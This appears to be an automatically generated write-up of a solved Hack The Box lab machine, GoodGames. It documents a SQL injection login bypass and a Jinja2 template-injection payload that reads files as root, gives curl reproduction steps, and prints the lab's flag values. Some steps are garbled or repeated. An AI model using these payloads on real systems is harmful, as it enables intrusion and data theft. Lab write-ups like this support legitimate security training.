# GoodGames (HTB machine 446)

- **Difficulty** 40 (Easy), Linux
- **Started** 2026-11-27T03:16:15Z, IP `10.129.96.71`
- **ArTeX task** 93
- **User flag** `2a9ece9d3062ab6b4d2fd1f191d88557` — accepted
- **Root flag** `13549dbd9d0cc8deeba21e1934151cc4` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 87 blobs referencing `10.129.96.71`.
- ArTeX task `93`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Server-Side Template Injection (Jinja2) in the admin dashboard /settings 'name' field leads to root RCE. (finding #182, `ssti`)
  - **high** — SQL injection in the login form (email field) at internal.goodgames.htb/login allows authentication bypass as the admin user. (finding #183, `sqli`)

## Evidence-backed expansion

### Enumeration

- Asset: internal-administration.goodgames.htb (asset 1262), served by http://10.129.96.71 (asset 1263), Werkzeug/2.0.2, Python 3.6.7, Flask "Volt Dashboard" template. (finding #182)
- Vulnerable interface: POST /settings, body parameter name (form also takes birthday, phone; email is read-only). (finding #182)
- Sink location: the <h4 class="h3">{{ name }}</h4> block of the settings page as rendered by the POST handler. (finding #182)
- Prerequisite: an authenticated admin session (_user_id=1); no CSRF token is required on /settings in the observed flow. (finding #182)
- Asset: 10.129.96.71:80, vhost internal.goodgames.htb (Host-header routing; no DNS needed). (finding #183)
- Server: Werkzeug/2.0.2 Python/3.9.2 (Flask) — the shop application ("GoodGames | Community and Store"), distinct from the internal-administration.goodgames.htb panel (Python 3.6) which is not affected by this finding. (finding #183)
- Interface: POST /login — parameter email (the password parameter is irrelevant to the bypass; it can be any value, e.g. x). (finding #183)
- Parameter-completeness note: email is proven injectable. Other inputs (/signup nickname, /password-reset) were exercised elsewhere in the engagement but were not confirmed injectable — out of scope of this finding. (finding #183)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #182 (critical, `ssti`) — Server-Side Template Injection (Jinja2) in the admin dashboard /settings 'name' field leads to root RCE.**
- **Enumeration / affected scope:** (1) Asset: internal-administration.goodgames.htb (asset 1262), served by http://10.129.96.71 (asset 1263), Werkzeug/2.0.2, Python 3.6.7, Flask "Volt Dashboard" template. (2) Vulnerable interface: POST /settings, body parameter name (form also takes birthday, phone; email is read-only). (3) Sink location: the <h4 class="h3">{{ name }}</h4> block of the settings page as rendered by the POST handler. (4) Prerequisite: an authenticated admin session (_user_id=1); no CSRF token is required on /settings in the observed flow.
- **Attack path:** The name field of the admin dashboard's settings form (POST /settings on internal-administration.goodgames.htb, 10.129.96.71:80) is passed to Jinja2 as a template instead of as data, so any authenticated admin user can inject template expressions and obtain root-level remote command execution inside the application container.
- **Key reproduction steps:** (1) Resolve the vhost without DNS by sending a Host header (or add 10.129.96.71 internal-administration.goodgames.htb to /etc/hosts). (2) GET /login, capture the hidden csrf_token. (3) POST /login with csrf_token, username=admin, password=<redacted>, login=Sign In → 302 Location: http://internal-administration.goodgames.htb/; the session cookie then decodes to {"_user_id":"1", ...} and GET /index returns 200. (The login=Sign In submit field is required; without it the login does not persist.) (4) GET /settings and confirm the form: <input ... id="first_name" name="name" ...> plus birthday, phone. (5) Send the probe: POST /settings with name={{7*7}}, birthday=01/01/1990, phone=12345. The response contains <h4 class="h3"> 49 </h4>. (6) Send the command payload: POST /settings with name={{ config.__class__.__init__.__globals__['os'].popen('id; hostname; whoami; ls -la /home; cat /home/augustus/user.txt').read() }} The response's <h4 class="h3"> block contains uid=0(root) gid=0(root) groups=0(root), hostname 3a453ab39d3d, and the contents of /home/augustus/user.txt.
- **Outcome / measured impact:** Payload variants executed live: 2 of 2 — {{7*7}} → 49 (single standalone 49 occurrence in the POST response at byte offset 25667) and {{ config.__class__.__init__.__globals__['os'].popen('id; hostname; whoami; ls -la /home; cat /home/augustus/user.txt; cat /root/root.txt').read() }} → uid=0(root) gid=0(root) groups=0(root). Command output recovered in one request: 6 command results (id, hostname, whoami, ls -la /home, cat user.txt; cat /root/root.txt was empty inside the container) from a single injected popen(...).read(). Data extracted: 1 flag — /home/augustus/user.txt = <hex omitted> (file is -rw-r----- root:1000, 33 bytes, i.e. only readable because the app runs as root). Reach: application container 172.19.0.2; /dev/sda1 mounted at /home/augustus, so the read crossed the container/host boundary. What the defense blocked: nothing — there is no sandboxing, input validation, or WAF; the only limitation observed is that the value is evaluated only in the POST /settings response (a later GET /settings renders {{7*7}} literally). Honest limits: a single instance/host was tested; of the two diagnostic attempts, one (step 43731/43732) failed only because of a host-side shell-quoting error, not because of any target defense, and was re-run successfully with fixed quoting (step 43736). Proof basis: executed live against the target.

**Finding #183 (high, `sqli`) — SQL injection in the login form (email field) at internal.goodgames.htb/login allows authentication bypass as the admin user.**
- **Enumeration / affected scope:** (1) Asset: 10.129.96.71:80, vhost internal.goodgames.htb (Host-header routing; no DNS needed). (2) Server: Werkzeug/2.0.2 Python/3.9.2 (Flask) — the shop application ("GoodGames | Community and Store"), distinct from the internal-administration.goodgames.htb panel (Python 3.6) which is not affected by this finding. (3) Interface: POST /login — parameter email (the password parameter is irrelevant to the bypass; it can be any value, e.g. x). (4) Parameter-completeness note: email is proven injectable. Other inputs (/signup nickname, /password-reset) were exercised elsewhere in the engagement but were not confirmed injectable — out of scope of this finding.
- **Attack path:** The login form of the GoodGames shop application (POST /login on vhost internal.goodgames.htb, i.e. 10.129.96.71:80) concatenates the email parameter directly into its SQL query. Submitting the tautology ' OR 1=1-- - in the email field, with any password, returns the first row of the users table — the administrator — and hands the unauthenticated attacker a fully valid loggedin: true admin session (id: 1, admin@goodgames.htb).
- **Key reproduction steps:** (1) Ensure name resolution for the vhost (no DNS for HTB vhosts, so add the Host mapping to /etc/hosts or use a Host: header): echo "10.129.96.71 internal.goodgames.htb" >> /etc/hosts (2) Confirm the baseline (unauthenticated, wrong credentials) — the app answers with a generic error page: curl -s -i --noproxy '*' -H "Host: internal.goodgames.htb" \ http://10.129.96.71/login | grep -i "Internal server error" (3) Send the injection, keeping the returned session cookie in a jar: curl -s --noproxy '*' -c cj.txt -H "Host: internal.goodgames.htb" \ http://10.129.96.71/login -o /dev/null (4) Use the cookie to load the profile as the administrator: curl -s --noproxy '*' -b cj.txt -H "Host: internal.goodgames.htb" \ http://10.129.96.71/profile | grep -A2 -i "profile</h4>\ | Nick:" Expected: <h4>admin's profile</h4> and Nick: admin / Email: admin@goodgames.htb.
- **Outcome / measured impact:** 1 of 1 injection payloads (' OR 1=1-- -) succeeded in producing an authenticated admin session — the only variant tried. 2 control requests behaved differently, confirming the behaviour is caused by the injection and not by the app being open: (a) email=test@test.com&password=<redacted> returns the generic Internal server error! page; (b) a genuinely self-registered account logs in as itself (<h4>{{7*7}}'s profile</h4>, Nick: {{7*7}}) — a normal, non-admin profile. Session depth reached: id=1 (the first/administrator row), confirmed both by decoding the Flask session cookie and by the rendered profile page (Nick: admin, Email: admin@goodgames.htb, Date joined: NULL). Not measured / not executed: the number of rows in the users table, enumeration of further rows / other users via UNION/ORDER BY, and the actual admin password reset via the reachable /password-reset form. These are *unverified* capabilities. Proof basis: executed live against the target (curl, no proxy).

### Privilege escalation

- **Finding #182 (critical) — Server-Side Template Injection (Jinja2) in the admin dashboard /settings 'name' field leads to root RCE.:** The name field of the admin dashboard's settings form (POST /settings on internal-administration.goodgames.htb, 10.129.96.71:80) is passed to Jinja2 as a template instead of as data, so any authenticated admin user can inject template expressions and obtain root-level remote command execution inside the application container.
- **Finding #183 (high) — SQL injection in the login form (email field) at internal.goodgames.htb/login allows authentication bypass as the admin user.:** The login form of the GoodGames shop application (POST /login on vhost internal.goodgames.htb, i.e. 10.129.96.71:80) concatenates the email parameter directly into its SQL query. Submitting the tautology ' OR 1=1-- - in the email field, with any password, returns the first row of the users table — the administrator — and hands the unauthenticated attacker a fully valid loggedin: true admin session (id: 1, admin@goodgames.htb).

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 446).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=93` has status `done`, completed `2026-11-27T03:24:19.934381+00:00`.
- Findings recorded for this task: 2 (finding IDs #182, #183).

### Source references

- Queue entry: `notes/queue.json` (id 446, slug `goodgames-446`, state `solved`, retired `true`).
- Task record: `data/tasks/93/` (50 files; task name `HTB GoodGames (10.129.96.71)`).
- Local ARTEX task DB findings: #182, #183.
- Captured transcripts: `data/transcripts/conv-183.jsonl`, `data/transcripts/conv-184.jsonl`, `data/transcripts/exp93-planner.jsonl`, `data/transcripts/exp93-worker-i1220.jsonl`, `data/transcripts/exp93-worker-i1226.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 87 blobs referencing `10.129.96.71`.
- Historical ARTEX run log: `.work/logs/box-446.log` (main checkout).
